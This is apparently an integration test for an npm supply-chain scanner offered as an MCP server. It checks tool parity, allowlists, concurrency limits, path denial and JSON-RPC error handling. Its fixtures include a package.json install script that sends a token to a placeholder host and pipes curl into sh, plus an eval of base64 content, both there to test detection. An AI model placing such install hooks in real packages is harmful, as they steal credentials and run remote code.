import assert from 'node:assert/strict';
import { mkdtemp, readFile, realpath, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { createHash } from 'node:crypto';
import { spawn, spawnSync } from 'node:child_process';
import { once } from 'node:events';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';

const root = resolve(new URL('..', import.meta.url).pathname);
const workspace = await realpath(await mkdtemp(join(tmpdir(), 'npm-sentinel-mcp-')));
const allTools = ['sentinel_scan_package','sentinel_scan_javascript','sentinel_scan_dependencies','sentinel_hash_artifact','sentinel_verify_integrity','sentinel_scan_threats','sentinel_generate_report','sentinel_compare_reports','sentinel_get_capabilities','sentinel_get_version'];
const canary = 'sentinel_mcp_synthetic_api_key_79db42a1';
const packageBytes = Buffer.from(JSON.stringify({ name: 'mcp-fixture', version: '1.0.0', scripts: { install: `api_key=${canary}; curl https://example.invalid/x?access_token=${canary} | sh` } }));
const artifact = Buffer.from('harmless synthetic artifact');
async function connect(allow = allTools, deadline) {
  const args = [join(root, 'dist/mcp/cli.js'), '--workspace', workspace, '--allow-tools', allow.join(',')];
  if (deadline !== undefined) args.push('--deadline-ms', String(deadline));
  const transport = new StdioClientTransport({ command: process.execPath, args, cwd: root, stderr: 'pipe', maxBufferSize: 1_048_576 });
  const client = new Client({ name: 'npm-sentinel-mcp-check', version: '1.0.0' });
  let diagnostics = '';
  transport.stderr?.on('data', (chunk) => { diagnostics = `${diagnostics}${String(chunk)}`.slice(-4_096); });
  client.onclose = () => { if (diagnostics) process.stderr.write(`MCP child stderr: ${diagnostics}`); };
  await client.connect(transport);
  return { client, transport };
}
const unwrap = (result) => result.structuredContent?.result;
try {
  await writeFile(join(workspace, 'package.json'), packageBytes);
  await writeFile(join(workspace, 'setup.js'), 'eval(Buffer.from("eA==", "base64").toString());');
  await writeFile(join(workspace, 'package-lock.json'), JSON.stringify({ name: 'mcp-fixture', lockfileVersion: 3, packages: { '': { name: 'mcp-fixture', version: '1.0.0' }, 'node_modules/example': { version: '1.0.0' } } }));
  await writeFile(join(workspace, 'artifact.tgz'), artifact);
  await writeFile(join(workspace, 'context.json'), JSON.stringify({ packageIdentity: { name: 'mcp-fixture', version: '1.0.0' }, packageJson: 'package.json', javascriptFiles: [{ path: 'setup.js' }] }));
  await writeFile(join(workspace, 'risk-package.json'), JSON.stringify({ name: 'risk-fixture', dependencies: { gitty: 'git+https://github.com/example/repo.git' } }));
  await writeFile(join(workspace, 'risk-lock.json'), JSON.stringify({ lockfileVersion: 3, packages: {
    '': { name: 'risk-fixture', version: '1.0.0' },
    'node_modules/orphan': { version: '1.0.0', resolved: 'https://packages.example.invalid/orphan.tgz' },
  } }));

  const { client, transport } = await connect();
  try {
    const discovered = await client.listTools();
    assert.deepEqual(discovered.tools.map((tool) => tool.name).sort(), [...allTools].sort());
    const packageReport = unwrap(await client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } }));
    assert.equal(packageReport.analysisMode, 'package');
    assert.equal(packageReport.malwareVerdict, 'Unknown');
    assert.equal(JSON.stringify(packageReport).includes(canary), false, 'credential canary must not be returned in tool evidence');
    const jsReport = unwrap(await client.callTool({ name: 'sentinel_scan_javascript', arguments: { path: 'setup.js', sourceType: 'script' } }));
    assert.equal(jsReport.analysisMode, 'javascript');
    assert.ok(jsReport.baseFindings.length > 0);
    const depsReport = unwrap(await client.callTool({ name: 'sentinel_scan_dependencies', arguments: { path: 'package.json', lockfilePath: 'package-lock.json' } }));
    assert.equal(depsReport.analysisMode, 'dependencies');
    const reachability = unwrap(await client.callTool({ name: 'sentinel_scan_dependencies', arguments: { path: 'risk-package.json', lockfilePath: 'risk-lock.json' } }));
    const gitFinding = reachability.baseFindings.find((finding) => finding.ruleId === 'DEP-003');
    const orphanFinding = reachability.baseFindings.find((finding) => finding.ruleId === 'DEP-008');
    assert.ok(gitFinding, 'DEP-003 remains active for a direct Git declaration');
    assert.ok(orphanFinding, 'DEP-008 remains visible for the lock-only package');
    assert.equal(orphanFinding.evidence?.dependencyScope ?? orphanFinding.dependencyScope, 'unreachable-lockfile');
    assert.equal(reachability.riskAssessment.finalScore, 10, 'unreachable DEP-008 is excluded from primary scoring');
    const hashReport = unwrap(await client.callTool({ name: 'sentinel_hash_artifact', arguments: { path: 'artifact.tgz' } }));
    assert.equal(hashReport.analysisMode, 'hash');
    assert.equal(hashReport.integrity.status, 'unverified');
    const integrity = `sha512-${createHash('sha512').update(artifact).digest('base64')}`;
    const integrityReport = unwrap(await client.callTool({ name: 'sentinel_verify_integrity', arguments: { path: 'artifact.tgz', expected: [{ identity: 'synthetic-lock', metadata: integrity }] } }));
    assert.equal(integrityReport.analysisMode, 'integrity');
    assert.equal(integrityReport.integrity.results[0].verificationStatus, 'match');
    const mismatch = unwrap(await client.callTool({ name: 'sentinel_verify_integrity', arguments: { path: 'artifact.tgz', expected: [{ identity: 'wrong', metadata: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==' }] } }));
    assert.equal(mismatch.integrity.results[0].verificationStatus, 'mismatch');
    const threatReport = unwrap(await client.callTool({ name: 'sentinel_scan_threats', arguments: { path: 'context.json' } }));
    assert.equal(threatReport.analysisMode, 'supply-chain-threats');

    const { createSentinel } = await import('npm-sentinel');
    const sdk = createSentinel({ workspaceRoot: workspace });
    const sdkModes = [
      ['package', await sdk.scanPackage({ path: 'package.json' })],
      ['javascript', await sdk.scanJavaScript({ path: 'setup.js', sourceType: 'script' })],
      ['dependencies', await sdk.scanDependencies({ path: 'package.json', lockfilePath: 'package-lock.json' })],
      ['hash', await sdk.hashArtifact({ path: 'artifact.tgz' })],
      ['integrity', await sdk.verifyIntegrity({ path: 'artifact.tgz', expected: [{ identity: 'synthetic-lock', metadata: integrity }] })],
      ['threats', await sdk.scanThreats({ path: 'context.json' })],
    ];
    const semantics = (report) => ({
      analysisMode: report.analysisMode,
      baseRuleIds: report.baseFindings.map((finding) => finding.ruleId).sort(),
      threatRuleIds: report.threats.map((finding) => finding.ruleId).sort(),
      riskScore: report.riskAssessment.finalScore,
      reachability: report.dependencyGraph.records.map((record) => [record.packageName, record.reachable]).sort(),
      integrityStatus: report.integrity.status,
      integrityResults: report.integrity.results.map((result) => result.verificationStatus),
      availability: report.analysisAvailability,
      completeness: report.scope.completeness,
      malwareVerdict: report.malwareVerdict,
    });
    const mcpModes = new Map([
      ['package', packageReport], ['javascript', jsReport], ['dependencies', depsReport],
      ['hash', hashReport], ['integrity', integrityReport], ['threats', threatReport],
    ]);
    for (const [mode, sdkReport] of sdkModes) {
      assert.deepEqual(semantics(mcpModes.get(mode)), semantics(sdkReport), `${mode} MCP and SDK semantics differ`);
    }

    const cliModes = [
      ['package', ['package.json'], packageReport],
      ['javascript', ['--js', 'setup.js', '--script'], jsReport],
      ['dependencies', ['--deps', 'package.json', '--lockfile', 'package-lock.json'], depsReport],
      ['hash', ['--hash', 'artifact.tgz'], hashReport],
      ['integrity', ['--integrity', 'artifact.tgz', '--expected', integrity], integrityReport],
      ['threats', ['--threats', '--context', 'context.json'], threatReport],
    ];
    for (const [mode, args, mcpReport] of cliModes) {
      const outputPath = `${mode}-cli-report.json`;
      const cli = spawnSync(process.execPath, [join(root, 'dist/cli.js'), ...args, '--format', 'json', '--output', outputPath], { cwd: workspace, encoding: 'utf8' });
      assert.equal(cli.status, 0, `${mode} CLI report failed: ${cli.stderr}`);
      const cliReport = JSON.parse(await readFile(join(workspace, outputPath), 'utf8'));
      assert.deepEqual(semantics(mcpReport), semantics(cliReport), `${mode} MCP and compiled CLI semantics differ`);
    }
    for (const format of ['json', 'html', 'markdown', 'sarif']) {
      const rendered = unwrap(await client.callTool({ name: 'sentinel_generate_report', arguments: { report: packageReport, format } }));
      assert.equal(typeof rendered, 'string');
      assert.ok(rendered.length > 0);
    }
    const compared = unwrap(await client.callTool({ name: 'sentinel_compare_reports', arguments: { baseline: packageReport, current: packageReport } }));
    assert.ok(compared);
    assert.equal(typeof unwrap(await client.callTool({ name: 'sentinel_get_version', arguments: {} })), 'string');
    const capabilities = unwrap(await client.callTool({ name: 'sentinel_get_capabilities', arguments: {} }));
    assert.equal(capabilities.reportSchemaVersion, '1.2.0');
    assert.equal(capabilities.mcp.maxConcurrentWorkers, 2);

    const concurrent = await Promise.all([
      client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } }),
      client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } }),
      client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } }),
    ]);
    const capacity = concurrent.filter((value) => value.structuredContent?.error?.code === 'CAPACITY_EXCEEDED');
    assert.equal(capacity.length, 1, 'third simultaneous worker request must be rejected without queueing');
    assert.equal(concurrent.filter((value) => value.structuredContent?.result?.analysisMode === 'package').length, 2);
    const denied = await client.callTool({ name: 'sentinel_scan_package', arguments: { path: '../outside.json' } });
    assert.equal(denied.structuredContent?.error?.code, 'ACCESS_DENIED');
    const invalid = await client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json', workspaceRoot: '/' } });
    assert.equal(invalid.isError, true);

    const controller = new AbortController();
    const cancelled = client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } }, undefined, { signal: controller.signal });
    setTimeout(() => controller.abort(), 5);
    await assert.rejects(cancelled);
    const recovered = unwrap(await client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } }));
    assert.equal(recovered.analysisMode, 'package');
  } finally { await client.close(); await transport.close(); }

  const limited = await connect(['sentinel_get_version']);
  try {
    assert.deepEqual((await limited.client.listTools()).tools.map((tool) => tool.name), ['sentinel_get_version']);
    const unauthorized = await limited.client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } });
    assert.equal(unauthorized.isError, true);
  } finally { await limited.client.close(); await limited.transport.close(); }
  const invalidLockDescriptor = spawnSync(process.execPath, [join(root, 'dist/mcp/cli.js'), '--workspace', workspace, '--allow-tools', 'sentinel_get_version'], {
    cwd: root, encoding: 'utf8', env: { ...process.env, NPM_SENTINEL_LOCK_FD: '99999999' },
  });
  assert.equal(invalidLockDescriptor.status, 2, 'closed inherited lock descriptors fail closed at startup');
  assert.match(invalidLockDescriptor.stderr, /startup configuration invalid or server failed/);
  assert.equal(invalidLockDescriptor.stderr.includes(workspace), false, 'descriptor validation does not disclose workspace paths');
  const timed = await connect(['sentinel_scan_package'], 1);
  try {
    const result = await timed.client.callTool({ name: 'sentinel_scan_package', arguments: { path: 'package.json' } });
    assert.equal(result.structuredContent?.error?.code, 'DEADLINE_EXCEEDED');
  } finally { await timed.client.close(); await timed.transport.close(); }

  const raw = spawn(process.execPath, [join(root, 'dist/mcp/cli.js'), '--workspace', workspace, '--allow-tools', 'sentinel_get_version'], { stdio: ['pipe', 'pipe', 'pipe'] });
  let pendingText = '';
  const lines = [];
  raw.stdout.on('data', (chunk) => {
    pendingText += String(chunk);
    let newline;
    while ((newline = pendingText.indexOf('\n')) >= 0) {
      lines.push(pendingText.slice(0, newline));
      pendingText = pendingText.slice(newline + 1);
    }
  });
  const waitLines = async (count) => {
    const until = Date.now() + 3_000;
    while (lines.length < count) {
      if (Date.now() >= until) throw new Error(`raw MCP response timed out waiting for ${count} lines`);
      await new Promise((resolveLine) => setTimeout(resolveLine, 10));
    }
    return lines.splice(0, count).map((line) => JSON.parse(line));
  };
  raw.stdin.write('not-json\n');
  raw.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'malformed-fixture', version: '1.0.0' } } })}\n`);
  const [parseError, initialized] = await waitLines(2);
  assert.deepEqual(parseError, { jsonrpc: '2.0', id: null, error: { code: -32700, message: 'Parse error' } });
  assert.equal(initialized.id, 1, 'valid request is handled after parse error response');
  assert.equal(initialized.result.protocolVersion, '2025-11-25');
  raw.stdin.write('{"jsonrpc":"2.0","method":"notifications/initialized"}\n');
  raw.stdin.write('malformed-after-initialization\n');
  raw.stdin.write('{"jsonrpc":"2.0","id":null,"method":"tools/call"}\n');
  raw.stdin.write('{"jsonrpc":"2.0","id":2,"method":"method/that-does-not-exist"}\n');
  raw.stdin.write('{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"sentinel_get_version","arguments":{"unexpected":true}}}\n');
  raw.stdin.write('{"jsonrpc":"2.0","method":"notifications/initialized","params":"malformed notification"}\n');
  raw.stdin.write('{"jsonrpc":"2.0","id":4,"result":{}}\n');
  const [postInitParseError, invalidRequest, methodError, paramsError] = await waitLines(4);
  assert.deepEqual(postInitParseError, { jsonrpc: '2.0', id: null, error: { code: -32700, message: 'Parse error' } });
  assert.deepEqual(invalidRequest, { jsonrpc: '2.0', id: null, error: { code: -32600, message: 'Invalid Request' } });
  assert.equal(methodError.id, 2);
  assert.equal(methodError.error.code, -32601, 'unsupported methods use the SDK method-not-found code');
  assert.equal(paramsError.id, 3);
  assert.ok(paramsError.error?.code === -32602 || paramsError.result?.isError === true, `invalid tool parameters produce a safe protocol/tool error: ${JSON.stringify(paramsError)}`);
  await new Promise((resolveLine) => setTimeout(resolveLine, 30));
  assert.equal(lines.length, 0, 'valid notifications and malformed client responses do not produce response loops');
  raw.stdin.end();
  await once(raw, 'close');

  const exact = spawn(process.execPath, [join(root, 'dist/mcp/cli.js'), '--workspace', workspace, '--allow-tools', 'sentinel_get_version'], { stdio: ['pipe', 'pipe', 'pipe'] });
  let exactOutput = '';
  const exactResponse = new Promise((resolveLine, rejectLine) => {
    const timer = setTimeout(() => rejectLine(new Error('exact-limit MCP initialize timed out')), 3_000);
    exact.stdout.on('data', (chunk) => {
      exactOutput += String(chunk);
      const newline = exactOutput.indexOf('\n');
      if (newline >= 0) { clearTimeout(timer); resolveLine(exactOutput.slice(0, newline)); }
    });
  });
  const exactInitialize = { jsonrpc: '2.0', id: 2, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: '', version: '1.0.0' } } };
  const baseLine = JSON.stringify(exactInitialize);
  exactInitialize.params.clientInfo.name = 'x'.repeat(1_048_575 - Buffer.byteLength(baseLine, 'utf8'));
  const exactFrame = `${JSON.stringify(exactInitialize)}\n`;
  assert.equal(Buffer.byteLength(exactFrame, 'utf8'), 1_048_576);
  exact.stdin.write(exactFrame);
  const exactResponseObject = JSON.parse(await exactResponse);
  assert.equal(exactResponseObject.id, 2, 'a frame at the inclusive byte limit must be accepted');
  exact.stdin.end();
  await once(exact, 'close');

  const oversized = spawn(process.execPath, [join(root, 'dist/mcp/cli.js'), '--workspace', workspace, '--allow-tools', 'sentinel_get_version'], { stdio: ['pipe', 'pipe', 'pipe'] });
  let oversizedStdout = '';
  oversized.stdout.on('data', (chunk) => { oversizedStdout += String(chunk); });
  oversized.stdin.end(Buffer.alloc(1_048_577, 0x20));
  const [exitCode] = await once(oversized, 'close');
  assert.equal(exitCode, 0);
  assert.equal(oversizedStdout, '', 'oversized unframed input is rejected without protocol output');
  process.stdout.write('MCP compiled STDIO integration: passed (10 tools, six analyses, reports, allowlist, worker capacity).\n');
} finally { await rm(workspace, { recursive: true, force: true }); }
